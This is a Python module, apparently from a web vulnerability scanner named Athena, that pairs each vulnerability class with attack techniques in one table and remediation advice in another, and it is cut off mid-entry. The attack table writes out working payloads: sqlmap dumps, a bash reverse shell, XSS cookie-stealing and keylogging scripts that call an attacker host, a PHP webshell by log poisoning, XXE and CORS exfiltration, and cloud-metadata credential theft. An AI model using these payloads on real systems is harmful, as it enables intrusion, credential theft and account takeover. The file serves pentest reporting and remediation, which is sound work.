import json
import csv
import os
import re
import urllib.request
import urllib.error
import urllib.parse
import xml.etree.ElementTree as ET
from datetime import datetime
from typing import Dict, List, Any, Optional, Tuple
import logging

from modules.cve_mapper import nvd_fetch_sync

# Attack knowledge base: for each vulnerability class, concrete techniques an
# attacker uses to compromise the target, what they gain, and the tools to do it.
ATTACK_KB: Dict[str, Dict[str, Any]] = {
    'SQL Injection': {
        'description': ('An attacker injects crafted SQL into unsanitized inputs to manipulate the database queries the application runs. '
            'Error/time/boolean differentials prove the backend concatenates user input into SQL. '
            'Business impact is total data compromise: authentication bypass, theft of all rows (credentials, PII, payments), and often remote code execution via DB functions (xp_cmdshell, INTO OUTFILE) or stacked queries.'),
        'attack_techniques': [
            'Automate detection/extraction with `sqlmap -u "https://target/page?id=1" --batch --dbs --dump` to enumerate databases and dump tables.',
            'Manual UNION extraction: `\' UNION SELECT 1,2,3-- -` to map columns, then `\' UNION SELECT username,password FROM users-- -` to steal credentials.',
            'Blind time-based confirmation: `\' AND SLEEP(5)-- -` to verify injection and map data character-by-character.',
            'Escalate to RCE on MSSQL via `EXEC xp_cmdshell \'whoami\'`, or on MySQL by writing a webshell with `INTO OUTFILE` into a web-accessible directory.',
        ],
        'attacker_gains': 'Complete read/write access to the database: user credentials, PII, financial records, and often full server compromise via command execution.',
        'tools': ['sqlmap', 'Burp Suite', 'SQLNinja', 'hashcat (crack dumped hashes)'],
    },
    'Command Injection': {
        'description': ('An attacker injects operating-system commands through unsanitized inputs that the server passes to a shell. '
            'Strict output patterns (uid=/gid=, root:x:0:0:, uname) or scaling time delays prove execution — a single slow response is never enough. '
            'Business impact is immediate remote code execution as the web-server user, leading to full host takeover, persistence, credential harvesting and lateral movement.'),
        'attack_techniques': [
            'Blind confirmation with timing: `?file=x; sleep 5` or `?file=x|sleep 5` and compare response times.',
            'Output-based extraction: `?ip=127.0.0.1; id` or `; whoami` to read command output directly in the response.',
            'Blind exfiltration over DNS/HTTP (OAST): `; curl http://YOUR-COLLABORATOR/id` and watch for the callback in Burp Collaborator.',
            'Establish a reverse shell: `; bash -i >& /dev/tcp/YOUR_IP/4444 0>&1` and connect with `nc -lvnp 4444`.',
        ],
        'attacker_gains': 'Arbitrary remote code execution as the web-server user, escalating to full system compromise, persistence, and lateral movement.',
        'tools': ['Burp Suite', 'commix', 'netcat', 'pwncat-cs'],
    },
    'XSS': {
        'description': ('An attacker injects script that executes in another user\'s browser, hijacking their session or actions. '
            'Athena confirms this with a double-canary differential: two unique tokens must both reflect unencoded in an executable HTML context while absent from the benign baseline — encoded or static matches are dropped, never reported. '
            'Business impact is session hijacking and account takeover for every victim who views the page, plus credential theft, defacement and malware delivery.'),
        'attack_techniques': [
            'Cookie theft: inject `<script>fetch("http://attacker/c?c="+document.cookie)</script>` and harvest session cookies from your listener.',
            'Session hijack end-to-end: replay the stolen cookie with `curl -H "Cookie: session=..." https://target/account` to take over the victim account.',
            'Keylogging / credential capture: inject `<script>document.addEventListener("keydown",e=>fetch("//attacker/k?k="+e.key))</script>` on a login page.',
            'Stored XSS escalation: if stored, hook the victim in BeEF and pivot to CSRF-based actions, password resets, or admin panel compromise.',
        ],
        'attacker_gains': 'Session hijacking, full account takeover, theft of credentials/PII, defacement, and malware delivery to every victim who views the page.',
        'tools': ['BeEF', 'XSStrike', 'dalfox', 'Burp Suite'],
    },
    'LFI': {
        'description': 'An attacker reads arbitrary files from the server filesystem by injecting path traversal into a file parameter.',
        'attack_techniques': [
            'Basic traversal reads: `?page=../../../../etc/passwd` or on Windows `..\\..\\windows\\win.ini`.',
            'PHP source disclosure: `?page=php://filter/convert.base64-encode/resource=config.php` then decode to read application source and hardcoded secrets.',
            'Log poisoning to RCE: inject `<?php system($_GET[\'c\']); ?>` via a User-Agent, then include `/var/log/apache2/access.log` and call `?c=id`.',
            'Environment disclosure: `?page=../../../../proc/self/environ` to leak HTTP headers, often containing internal paths and config.',
        ],
        'attacker_gains': 'Read application source, configuration files, and OS secrets; commonly escalates to remote code execution via log poisoning.',
        'tools': ['Burp Suite', 'dotdotpwn', 'ffuf', 'liffy'],
    },
    'SSRF': {
        'description': 'An attacker tricks the server into making requests to internal/cloud resources it should not reach.',
        'attack_techniques': [
            'Cloud metadata theft: `?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/` to extract cloud IAM keys.',
            'Internal network scanning: `?url=http://127.0.0.1:3306` or scan internal ranges to map services unreachable from outside.',
            'Local file reads: `?url=file:///etc/passwd` if the URL handler supports file schemes.',
            'RCE via gopher/Redis: use `gopher://` to talk to an internal Redis and write an authorized key or a webshell.',
        ],
        'attacker_gains': 'Cloud credentials, access to internal services, database exposure, and frequently remote code execution on adjacent infrastructure.',
        'tools': ['SSRFmap', 'gopherus', 'Burp Collaborator', 'curl'],
    },
    'XXE': {
        'description': 'An attacker abuses an XML parser that processes external entities to read files or reach internal systems.',
        'attack_techniques': [
            'Local file read: `<!DOCTYPE x [<!ENTITY f SYSTEM "file:///etc/passwd">]>` and reference `&f;` in the XML body.',
            'Blind OOB exfiltration: `<!ENTITY f SYSTEM "http://attacker/exfil?d=%file;">` to leak file contents over HTTP/DNS.',
            'SSRF via parameter entities: `<!ENTITY f SYSTEM "http://169.254.169.254/latest/meta-data/">` to probe internal hosts.',
            'RCE when PHP expects handler is enabled: `<!ENTITY f SYSTEM "expect://id">`.',
        ],
        'attacker_gains': 'Read sensitive files, SSRF into internal networks, and in some stacks remote code execution.',
        'tools': ['Burp Suite', 'OWASP XXE payloads', 'xml external entity testers'],
    },
    'Open Redirect': {
        'description': 'An attacker abuses a redirect parameter to send victims to a malicious site while keeping a trusted-looking URL.',
        'attack_techniques': [
            'Chain with OAuth/SSO: craft `https://target/login?redirect=https://attacker/` to steal OAuth tokens and codes on callback.',
            'Phishing: send `https://target/?next=//evil.com` links that appear legitimate to trick users into entering credentials.',
            'Bypass SSRF/WAF filters: use redirects as an SSRF primitive where URL validation is done only on the first hop.',
        ],
        'attacker_gains': 'OAuth/SSO token theft (account takeover), highly effective phishing, and WAF/SSRF filter bypass.',
        'tools': ['Burp Suite', 'oauth-metadata', 'openredirects scanners'],
    },
    'CRLF Injection': {
        'description': 'An attacker injects carriage-return/line-feed characters to add arbitrary HTTP headers or split responses.',
        'attack_techniques': [
            'Header injection: `?url=%0d%0aSet-Cookie:%20admin=true` to poison server-side headers and cookies.',
            'Response splitting: inject `%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1 200 OK...` to confuse proxies and cache malicious content.',
            'Cache poisoning: inject a Location header so the CDN caches a redirect to an attacker-controlled page.',
        ],
        'attacker_gains': 'Session fixation, stored/reflected XSS via injected headers, web-cache poisoning, and log injection.',
        'tools': ['crlfuzz', 'Burp Suite'],
    },
    'Host Header Injection': {
        'description': ('An attacker supplies a forged Host header to influence how the application builds URLs and routes requests. '
            'Athena confirms this with a differential: a unique marker host must reflect with the forged Host but be absent with the legitimate Host — static pages containing "evil.com" are not findings. '
            'Business impact is password-reset poisoning (reset links leak to the attacker → account takeover), web-cache poisoning, and routing to hidden internal vhosts.'),
        'attack_techniques': [
            'Password-reset poisoning: send `Host: attacker.com` on a reset request; the email contains a poisoned link that leaks the reset token to the attacker.',
            'Cache poisoning: poison a cached page with an attacker Host header so all visitors receive attacker-controlled content.',
            'Virtual-host routing bypass: reach hidden vhosts or admin panels by setting unexpected Host headers.',
        ],
        'attacker_gains': 'Account takeover via poisoned password-reset links, web-cache poisoning, and access to internal vhosts.',
        'tools': ['Burp Suite', 'Host Header Injection scanner', 'can-i-take-over-xyz'],
    },
    'Web Cache Poisoning': {
        'description': ('An attacker manipulates unkeyed inputs (headers, cookies, query params) so the cache stores attacker-controlled content served to everyone. '
            'Athena confirms this with a unique per-probe marker (athena-<rand>.evil-test.com) that must reflect with the poison header but be absent without it — generic "evil.com" matches are discarded as footer noise. '
            'Business impact is stored mass compromise: every visitor of the poisoned URL receives attacker script (mass session theft, malware, account takeover).'),
        'attack_techniques': [
            'Discover unkeyed inputs with Burp Param Miner: audit for headers/params that change the response but are not part of the cache key.',
            'Poison via unkeyed header: send `X-Forwarded-Host: evil.com` and a cache-buster param so the CDN caches a page with attacker-controlled script URLs.',
            'Poison via unkeyed cookie/query: vary a cookie or parameter to inject attacker content into a shared cached response.',
            'Wait for the cache to serve the poisoned copy, then trigger it against the victim/admin (often combined with a stored XSS payload).',
        ],
        'attacker_gains': 'Stored attacker-controlled content delivered to every visitor of the poisoned URL, enabling mass session theft, malware delivery, and account takeover.',
        'tools': ['Burp Suite Param Miner', 'cache poisoning extensions', 'nuclei'],
    },
    'HTTP Parameter Pollution': {
        'description': 'An attacker sends duplicate or conflicting parameters to confuse the server into applying attacker-controlled values.',
        'attack_techniques': [
            'Send `?user=admin&user=victim` and observe which value wins to bypass filters or override server-side logic.',
            'Bypass WAF/regex on single-parameter validation by smuggling the malicious value in a second occurrence.',
            'Chain with auth/price fields: duplicate `role` or `price` parameters to escalate privileges or alter transactions.',
        ],
        'attacker_gains': 'Input-validation bypass, privilege escalation, and tampering with business logic (prices, roles, amounts).',
        'tools': ['Burp Suite', 'HPP testers'],
    },
    'Authentication Bypass': {
        'description': 'An attacker defeats the login or session mechanism to gain unauthorized access without valid credentials.',
        'attack_techniques': [
            'Default/weak credentials: `hydra -l admin -P /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt target http-post-form "/login:user=^USER^&pass=^PASS^:F=Invalid"`.',
            'SQLi login bypass: `user=\' OR 1=1-- -` with any password when login queries are concatenated.',
            'JWT tampering: try `alg:none`, or crack a weak HS256 secret with `hashcat`/`jwt_tool` and forge an admin token.',
            'Response/cookie manipulation: flip `isAdmin=false` cookies or 302 bypasses on admin endpoints.',
        ],
        'attacker_gains': 'Unauthorized access as any user, frequently full administrative control of the application.',
        'tools': ['Hydra', 'jwt_tool', 'Burp Suite', 'hashcat'],
    },
    'Default Credentials': {
        'description': 'A service is reachable with well-known default usernames/passwords that were never changed.',
        'attack_techniques': [
            'Try service defaults: `admin/admin`, `root/root`, Tomcat `tomcat/tomcat`, SNMP `public/private`, router `admin/password`.',
            'Automate with Nmap NSE: `nmap -sV -p- --script ftp-anon,mysql-empty-password,redis-info,http-default-accounts <target>`.',
            'Credential stuffing the found defaults across other exposed services and web logins.',
        ],
        'attacker_gains': 'Direct service compromise and access to the underlying application/data, often a stepping stone to full host takeover.',
        'tools': ['Hydra', 'Medusa', 'Nmap NSE', 'default-credentials lists'],
    },
    'IDOR': {
        'description': 'An attacker changes object identifiers (IDs) in requests to access resources belonging to other users.',
        'attack_techniques': [
            'Sequential enumeration: change `/users/1` to `/users/2`, `/users/3` and record which objects you can read.',
            'Swap references: replace your account ID with a target ID in profile, order, or payment API calls.',
            'Automate authorization checks with Burp Autorize/AuthMatrix to compare responses with and without a session.',
        ],
        'attacker_gains': 'Access, modification, and theft of other users\' PII, documents, orders, and payment data — a direct data-breach primitive.',
        'tools': ['Burp Autorize', 'AuthMatrix', 'Caido', 'curl'],
    },
    'CSRF': {
        'description': 'An attacker forces a victim\'s browser to perform unintended state-changing requests against the logged-in app.',
        'attack_techniques': [
            'Auto-submitting form: host a page with `<form action="https://target/change_password" method="POST"><input name="password" value="hacked"></form>` + auto-submit script and lure the victim.',
            'GET-based CSRF: `https://target/transfer?amount=1000&to=attacker` loaded as `<img src=...>` in the victim\'s session.',
            'Token bypass: if CSRF tokens are validated loosely, strip them or use same-site bypasses.',
        ],
        'attacker_gains': 'Account takeover (password/email change), financial transfers, and privilege escalation performed under the victim\'s session.',
        'tools': ['Burp CSRF PoC generator', 'XSRFProbe'],
    },
    'Subdomain Takeover': {
        'description': 'A subdomain points at a third-party service (S3, Heroku, GitHub Pages) that is no longer claimed by the target.',
        'attack_techniques': [
            'Fingerprint dangling DNS: resolve the subdomain, confirm a CNAME to an unclaimed provider (e.g., `<name>.herokudns.com` or an S3 bucket).',
            'Claim the resource on the provider: create the bucket/app/page and confirm you now control the subdomain\'s content.',
            'Host malicious content on the legit-looking domain to phish or to set cookies on the parent domain.',
        ],
        'attacker_gains': 'Full control of content on a trusted subdomain: phishing, malware hosting, and session-cookie theft against the parent domain.',
        'tools': ['subjack', 'subover', 'nuclei (takeover templates)', 'can-i-take-over-xyz'],
    },
    'Open API Endpoint': {
        'description': 'An API endpoint returns meaningful data without authentication, exposing application logic and data.',
        'attack_techniques': [
            'Enumerate endpoints (`/api/v1/users`, `/api/orders`, `/api/admin/*`) with `ffuf -w endpoints.txt -u https://target/FUZZ`.',
            'Interact directly with `curl https://target/api/v1/users` to collect exposed records.',
            'Escalate by chaining with IDOR: enumerate sequential IDs on the open endpoints to pull every record.',
        ],
        'attacker_gains': 'Unauthenticated access to application data, and a launchpad for IDOR/data-breach chains.',
        'tools': ['ffuf', 'curl', 'Postman', 'nuclei'],
    },
    'Exposed .git': {
        'description': 'The `.git` directory is served, letting an attacker reconstruct the full application source code.',
        'attack_techniques': [
            'Reconstruct the repository: `git-dumper https://target/.git/ repo/` to download objects and index.',
            'Mine history for secrets: `git log -p` to find passwords, API keys, and cloud credentials committed in the past.',
            'Dump the working tree and audit for hardcoded secrets and backdoors with `trufflehog` or `gitleaks`.',
        ],
        'attacker_gains': 'Full source code, hardcoded credentials/API keys, and the ability to find 0-day style bugs quickly.',
        'tools': ['git-dumper', 'GitTools', 'gitleaks', 'trufflehog'],
    },
    'Exposed Sensitive File': {
        'description': 'A sensitive file (e.g., `.env`, backups, configs) is publicly accessible and leaks secrets or data.',
        'attack_techniques': [
            'Fetch the file: `curl https://target/.env` and extract database passwords, API keys, and framework secrets.',
            'Probe backups/artifacts: `/.git/..`, `/backup.zip`, `/config.php.bak`, `/.env.backup` with a wordlist.',
            'Use leaked cloud keys: check `aws configure` or GCP/Firebase keys for live access to cloud resources.',
        ],
        'attacker_gains': 'Database and cloud credentials, application secrets, leading to full data and infrastructure compromise.',
        'tools': ['curl', 'feroxbuster', 'nuclei', 'gitleaks'],
    },
    'Sensitive Information Disclosure': {
        'description': ('The application leaks internal details (versions, stack traces, source comments, phpinfo) useful for attack targeting. '
            'A phpinfo() page (e.g. PHP 8.1.34) discloses the exact interpreter, extensions, environment variables, paths and server config — a blueprint for version-specific exploits. '
            'Business impact is precision targeting: the attacker skips guessing and goes straight to working CVEs, credential paths and config locations.'),
        'attack_techniques': [
            'Mine responses: grep HTML/comments/JS for internal paths, emails, tokens, and stack traces.',
            'Version-based targeting: fingerprint exposed versions (`Server`, `phpinfo()`) and match against public CVEs.',
            'Chain disclosures with other bugs (e.g., internal paths + LFI, version + known exploit) to escalate.',
        ],
        'attacker_gains': 'Reconnaissance to build precise, reliable exploits; internal paths enable LFI and further compromise.',
        'tools': ['Burp Suite', 'grep', 'nuclei', 'whatweb'],
    },
    'Directory Listing': {
        'description': ('The server lists directory contents, exposing files that should be hidden. '
            'Athena only reports this when a strict "Index of /" marker plus 2+ listing indicators are present on a directory-like URL — generic pages are never flagged. '
            'Business impact is direct file disclosure: backups (.sql/.zip), configs, uploads and source that shortcut to credential theft and RCE.'),
        'attack_techniques': [
            'Browse the listing with `curl https://target/uploads/` to find user-uploaded files, backups, and source.',
            'Look for backup archives (`db.sql`, `backup.zip`, `site.tar.gz`) that contain databases or configs.',
            'Combine with disclosed file names to target specific sensitive files directly.',
        ],
        'attacker_gains': 'Exposure of sensitive files, credentials, and backups; a shortcut to full data compromise.',
        'tools': ['curl', 'dirsearch', 'gobuster'],
    },
    'Security Headers': {
        'description': ('Missing or weak security headers remove browser-enforced protections against common client-side attacks. '
            'Absent X-Frame-Options/CSP/HSTS/X-Content-Type-Options leaves clickjacking, MIME-sniffing, TLS-downgrade and XSS amplification open on every page that lacks them. '
            'Business impact is client-side compromise at scale: session theft, credential capture and weakened transport for all users.'),
        'attack_techniques': [
            'Clickjacking: if `X-Frame-Options`/`frame-ancestors` is absent, iframe the sensitive page and trick the victim into clicking invisible buttons.',
            'MIME sniffing: absent `X-Content-Type-Options` lets you upload HTML/JS disguised as images and run script in the victim\'s origin.',
            'Missing HSTS/CSP: strip TLS in MITM scenarios or execute injected script that a proper CSP would block.',
        ],
        'attacker_gains': 'Session theft via clickjacking, stored XSS amplification, and weakened transport security.',
        'tools': ['securityheaders.com', 'Burp Suite', 'nuclei'],
    },
    'Server Version Disclosure': {
        'description': 'The server/tech version is exposed, letting an attacker target it with known public exploits.',
        'attack_techniques': [
            'Identify the exact version from `Server`/`X-Powered-By` headers or error pages.',
            'Cross-reference the version with public CVE databases and exploit kits.',
            'Run `nuclei -u https://target` with technology-specific templates to confirm exploitable versions.',
        ],
        'attacker_gains': 'A precise target for version-specific exploits (e.g., Apache/Struts/WordPress RCE chains).',
        'tools': ['whatweb', 'nmap -sV', 'nuclei', 'NVD/CVE search'],
    },
    'Insecure Cookie Configuration': {
        'description': 'Cookies are set without Secure/HttpOnly/SameSite attributes, exposing sessions to theft.',
        'attack_techniques': [
            'Steal over plaintext: on HTTP, sniff the session cookie with Wireshark/tcpdump on a shared network.',
            'Exfil via XSS: without HttpOnly, `document.cookie` sends the session to the attacker.',
            'Cross-site leakage: without SameSite, CSRF-style requests carry the cookie to attacker-controlled actions.',
        ],
        'attacker_gains': 'Session hijacking and full account takeover.',
        'tools': ['Burp Suite', 'Wireshark', 'browser devtools'],
    },
    'CORS': {
        'description': 'An overly permissive CORS policy lets malicious origins read cross-origin responses and sensitive data.',
        'attack_techniques': [
            'Send `Origin: https://evil.com` (or `null`) and check if the response reflects `Access-Control-Allow-Origin: https://evil.com` with `Allow-Credentials: true`.',
            'From evil.com, read the victim\'s API data: `fetch("https://target/api/profile", {credentials:"include"}).then(r=>r.text()).then(t=>new Image().src="//attacker/?"+btoa(t))`.',
            'Chain with a stored XSS on any allowed origin to steal targeted user data.',
        ],
        'attacker_gains': 'Exfiltration of authenticated API responses and PII belonging to any victim that visits the attacker\'s page.',
        'tools': ['Burp Suite', 'corsy', 'nuclei'],
    },
    'GraphQL Introspection': {
        'description': 'GraphQL introspection is enabled, revealing the entire schema including hidden queries and mutations.',
        'attack_techniques': [
            'Introspect: POST `{"query":"{__schema{queryType{fields{name}} types{name fields{name}}}}"}` to enumerate the full API surface.',
            'Discover sensitive mutations (e.g., `updateUserRole`, `resetPassword`) and call them unauthenticated or with a low-privilege token.',
            'Mass-extract data via crafted queries if authorization checks are missing on nested resolvers.',
        ],
        'attacker_gains': 'Mapping of the whole data model and typically unauthenticated data access or privilege escalation.',
        'tools': ['graphql-cop', 'graphql introspection clients', 'Burp Suite'],
    },
    'JWT': {
        'description': 'A JWT token is exposed or weakly protected, enabling forgery or theft of authentication tokens.',
        'attack_techniques': [
            'Decode the token: `jwt_tool <token>` to inspect claims; if `alg=none` is accepted, forge any user.',
            'Algorithm confusion: for RS256-signed tokens, try HS256 with the public key as the HMAC secret (`jwt_tool -X k -pk public.pem`).',
            'Crack weak secrets: `hashcat -m 16500 token.txt wordlist.txt` to recover the signing key and mint tokens.',
            'If stolen via exposed source/cookie, replay it directly to impersonate the user.',
        ],
        'attacker_gains': 'Forged or stolen authentication tokens → complete account and admin takeover.',
        'tools': ['jwt_tool', 'jwtcat', 'hashcat', 'Burp Suite'],
    },
    'Race Condition': {
        'description': 'Concurrent requests can be processed before state is updated, letting an attacker win a race to repeat a restricted action.',
        'attack_techniques': [
            'Send N simultaneous requests with Turbo Intruder to a critical operation (coupon redemption, account top-up, file upload).',
            'Exploit ToC/ToU: race the "check balance" then "transfer" to spend the same funds twice.',
            'Use race windows in account creation/likes/withdrawals to multiply resources or bypass one-time constraints.',
        ],
        'attacker_gains': 'Double-spend of funds, unlimited discounts, mass resource grants, and business-logic bypasses.',
        'tools': ['Burp Turbo Intruder', 'race-the-web', 'Caido'],
    },
    'Prototype Pollution': {
        'description': 'An attacker pollutes the JavaScript object prototype via `__proto__`/`constructor.prototype`, altering app-wide behavior.',
        'attack_techniques': [
            'Inject `{"__proto__":{"isAdmin":true}}` into JSON-parsed inputs (settings, merge endpoints).',
            'Find gadget chains in the app\'s libraries where polluted properties lead to XSS or code execution.',
            'Use PPFuzz to detect and confirm server-side/client-side pollution endpoints.',
        ],
        'attacker_gains': 'Client-side XSS and, with a suitable gadget chain, server-side remote code execution.',
        'tools': ['PPFuzz', 'Burp Suite', 'browser devtools'],
    },
    'Firebase': {
        'description': 'Firebase configuration or credentials are exposed, typically leaving a database publicly readable/writable.',
        'attack_techniques': [
            'Read the exposed config for the database URL, then hit the REST endpoint: `curl https://PROJECT.firebaseio.com/.json`.',
            'If rules allow write access, inject/modify records with a PUT to `.json` or specific paths.',
            'Steal exposed API keys/credentials and check for broader GCP/Firebase administrative access.',
        ],
        'attacker_gains': 'Read/write access to user databases and PII, and often cloud service compromise.',
        'tools': ['curl', 'firebase-tools', 'Burp Suite'],
    },
}

# Types whose names contain these keys map to a canonical ATTACK_KB entry.
ATTACK_KB_MAP = [
    ('Web Cache Poisoning', 'Web Cache Poisoning'),
    ('SQL Injection', 'SQL Injection'),
    ('Command Injection', 'Command Injection'),
    ('Cross-Site Scripting', 'XSS'),
    ('DOM-Based Cross-Site Scripting', 'XSS'),
    ('Local File Inclusion', 'LFI'),
    ('Path Traversal', 'LFI'),
    ('Server-Side Request Forgery', 'SSRF'),
    ('XML External Entity', 'XXE'),
    ('Open Redirect', 'Open Redirect'),
    ('CRLF Injection', 'CRLF Injection'),
    ('Host Header Injection', 'Host Header Injection'),
    ('HTTP Parameter Pollution', 'HTTP Parameter Pollution'),
    ('Authentication Bypass', 'Authentication Bypass'),
    ('Default Credentials', 'Default Credentials'),
    ('IDOR', 'IDOR'),
    ('CSRF', 'CSRF'),
    ('Subdomain Takeover', 'Subdomain Takeover'),
    ('Open API Endpoint', 'Open API Endpoint'),
    ('Exposed .git', 'Exposed .git'),
    ('Exposed Sensitive File', 'Exposed Sensitive File'),
    ('Sensitive Information', 'Sensitive Information Disclosure'),
    ('Sensitive Comment', 'Sensitive Information Disclosure'),
    ('phpinfo', 'Sensitive Information Disclosure'),
    ('Directory Listing', 'Directory Listing'),
    ('Missing Security Header', 'Security Headers'),
    ('Weak Security Header', 'Security Headers'),
    ('Server Version Disclosure', 'Server Version Disclosure'),
    ('Insecure Cookie', 'Insecure Cookie Configuration'),
    ('Permissive CORS', 'CORS'),
    ('Dangerous CORS', 'CORS'),
    ('GraphQL', 'GraphQL Introspection'),
    ('JWT', 'JWT'),
    ('Race Condition', 'Race Condition'),
    ('Prototype Pollution', 'Prototype Pollution'),
    ('Firebase', 'Firebase'),
]

# ---------------------------------------------------------------------------
# Consolidated remediation knowledge base
# ---------------------------------------------------------------------------
# One concrete, copy-pasteable fix per weakness class.  A finding type is
# matched against ``match_key`` (substring, case-insensitive) in list order,
# so the most specific class wins: ``NoSQL Injection`` is checked before
# ``SQL Injection``, ``Server-Side Template Injection`` before the generic
# ``Template Injection``.
#
# Rules this table exists to enforce:
#   * every detected finding resolves to a REAL fix - the old
#     "investigate against vendor guidance, apply the fix" placeholder is
#     gone; it told a pentester nothing they could act on;
#   * severity is taken from the finding itself (see
#     ``generate_recommendations``), never guessed from the fix template;
#   * findings that share a class collapse into ONE consolidated entry
#     (``Directory Listing`` / ``Directory Listing Enabled`` used to render
#     twice with two different severities).
FIX_KB: List[Tuple[str, str, str]] = [
    # (match_key, issue label shown in the report, concrete fix)
    # --- injection classes -------------------------------------------------
    ('Server-Side Template Injection', 'Server-Side Template Injection',
     'Never render user input as a template. Pass user data as template '
     'variables into a fixed template string, and sandbox the engine '
     '(Jinja2 SandboxedEnvironment / Twig sandbox policy, no attribute and '
     'import access). Upgrade the template library, then re-test the exact '
     'URL with {{7*7}} and a harmless canary to confirm it echoes literally '
     'instead of evaluating.'),
    ('Template Injection', 'Template Injection',
     'Do not compile user input into templates. Bind user data as variables '
     'only, disable dynamic template construction and engine reflection '
     '(SSTI primitives such as attr/underscore access), upgrade the engine, '
     'and re-test with {{7*7}} to confirm the expression is no longer '
     'evaluated.'),
    ('XPath Injection', 'XPath Injection',
     'Use parameterised/compiled XPath queries with variable binding instead '
     'of string concatenation, allowlist the expected input shape (no quotes, '
     'no operators), and escape values before they enter the query. Apply '
     'the same fix at every data-access layer, then re-run the boolean '
     'bypass payload to confirm both branches return the same result.'),
    ('LDAP Injection', 'LDAP Injection',
     'Escape all user input for LDAP filter syntax (RFC 4515 escaping, or a '
     'parameterised LDAP API such as JNDI compound filters) and allowlist '
     'attribute names - never interpolate them. Reject unbalanced filters '
     'such as *)(uid=*))(|(uid=* before the bind, then re-test the OR and '
     'filter payloads to confirm the escape holds.'),
    ('NoSQL Injection', 'NoSQL Injection',
     'Never build queries from parsed JSON bodies or operator objects: use '
     'the driver query API with typed, allowlisted keys and reject $-style '
     'operators coming from user input. Type-check every field (force '
     'strings/booleans server-side), then re-run the payload to confirm the '
     'operator is inert.'),
    ('SQL Injection', 'SQL Injection',
     'Replace string-built queries with parameterised statements / prepared '
     'queries everywhere (ORM raw-query calls included), give the app a '
     'least-privilege DB account (no DDL/file privileges), and turn off '
     'detailed DB error output. WAF rules are a stopgap, not the fix. '
     'Confirm with sqlmap on the same URL reporting no injectable '
     'parameters.'),
    ('Command Injection', 'Command Injection',
     'Stop passing user input to a shell: call the executable directly with '
     'an argument array (subprocess with shell=False, ProcessBuilder argv), '
     'allowlist permitted argument values, and reject separators (; | & ` '
     '$( ). Where a shell is unavoidable, escape every argument for that '
     'shell. Re-test the original payload for a non-executing response.'),
    ('Argument Injection', 'Argument Injection',
     'Validate user input as data, not as arguments: allowlist exact values '
     'and reject anything that starts with a dash (-) or could be read as a '
     'flag. Use an argument array instead of a shell string, and pin the '
     'option set on the invoked tool, then re-test.'),
    ('CRLF Injection', 'CRLF Injection',
     'Strip or reject CR/LF and other control characters from every value '
     'that reaches a header or response, and build redirects from '
     'server-side config rather than request data. Verify with a '
     '%0d%0aSet-Cookie probe that no extra header is emitted.'),
    ('HTTP Request Smuggling', 'HTTP Request Smuggling',
     'Run HTTP/2 end-to-end or make the front-end and back-end parse '
     'framing identically: disable request splitting features, never allow '
     'both Content-Length and Transfer-Encoding to be honoured, and normalise '
     'ambiguous CL/TE requests at the proxy. Re-test with the classic '
     'CL.TE/TE.CL probes for a desynchronised response.'),
    ('Host Header Injection', 'Host Header Injection',
     'Never trust the Host header for URL generation: configure an explicit '
     'server_name/allowed-host allowlist and reject unknown hosts (400), '
     'build password-reset and canonical links from a fixed base URL in '
     'config, and normalise the header at the proxy. Re-send the forged '
     'Host to confirm it is rejected.'),
    ('Header Injection', 'Header Injection',
     'Reject CR/LF and control characters in any value written to an HTTP '
     'header (Location, Set-Cookie, custom), and never reflect request '
     'values into headers without validation. Re-test with %0d%0a payloads.'),
    ('DOM-Based', 'DOM-Based Cross-Site Scripting',
     'Treat the DOM as an output sink: never assign user-controlled values '
     '(location.hash/search, postMessage) to innerHTML/eval/document.write. '
     'Use textContent and set safe URLs, add a CSP, and re-test the same '
     'payload in the browser.'),
    ('Cross-Site Scripting', 'Cross-Site Scripting',
     'Encode output for its context (HTML, attribute, JS, URL) using the '
     'framework encoder, keep autoescaping on for templates, and never use '
     'innerHTML/eval/document.write on user data. Ship a Content-Security-'
     'Policy (no unsafe-inline) as defence in depth, then re-run the payload '
     'to confirm it renders inert.'),
    ('DOM XSS', 'DOM-Based Cross-Site Scripting',
     'Treat the DOM as an output sink: never assign user-controlled values '
     '(location.hash/search, postMessage) to innerHTML/eval/document.write. '
     'Use textContent and set safe URLs, add a CSP, and re-test the same '
     'payload in the browser.'),
    ('XSS', 'Cross-Site Scripting',
     'Context-aware output encoding on every reflection plus a strict '
     'Content-Security-Policy (no unsafe-inline), keep template autoescaping '
     'enabled and sanitize any rich HTML with an allowlist sanitizer. '
     'Re-run dalfox/the original payload to confirm zero execution.'),
    ('CSRF', 'CSRF',
     'Require a per-session anti-CSRF token on every state-changing request '
     '(and validate it server-side), set session cookies to SameSite=Lax or '
     'Strict plus Secure/HttpOnly, and verify Origin/Sec-Fetch-Site for '
     'cross-site POSTs. Add re-authentication on sensitive actions, then '
     'replay the cross-site request to confirm it is rejected.'),
    ('Server-Side Request Forgery', 'SSRF',
     'Allowlist outbound destinations (host + resolved IP), and hard-block '
     'loopback, RFC1918, link-local 169.254.169.254 and IPv6 metadata '
     'ranges - re-validating after DNS resolution and refusing redirects. '
     'Use a network egress proxy for anything that must fetch URLs, then '
     're-test the metadata and internal-IP payloads.'),
    ('SSRF', 'SSRF',
     'Allowlist outbound destinations (host + resolved IP) and deny '
     'loopback, private ranges and the cloud metadata address 169.254.169.254 '
     'post-DNS-resolution; do not follow redirects to unlisted hosts. '
     'Re-test the original URL parameter to confirm the fetch is refused.'),
    ('XML External Entity', 'XXE',
     'Disable DTDs and external entity resolution in every XML parser '
     '(XMLParser(disable_entities=True), set feature '
     'http://apache.org/xml/features/disabling-doctype-decl, lxml '
     'resolve_entities=False), and use JSON instead where XML is not '
     'required. Re-send the DOCTYPE payload to confirm no entity is '
     'expanded.'),
    ('XXE', 'XXE',
     'Turn off DTD processing / external entities on every XML parse path '
     '(including SOAP, SVG, DOCX and import jobs) and prefer JSON. Re-test '
     'with a file-exfil entity to confirm nothing is resolved.'),
    ('Insecure Deserialization', 'Insecure Deserialization',
     'Stop deserialising untrusted data: use JSON/XML with a schema, or '
     'sign/encrypt serialized blobs (HMAC over the payload) and verify '
     'before parse. Remove gadget-reachable classes/allowlist types, upgrade '
     'the library, then re-test the payload to confirm rejection.'),
    ('Deserialization', 'Insecure Deserialization',
     'Do not deserialize attacker-controlled data; prefer a schema-validated '
     'format, or authenticate blobs with an HMAC/signature before parsing and '
     'restrict allowed classes. Re-test with the original gadget payload.'),
    ('Prototype Pollution', 'Prototype Pollution',
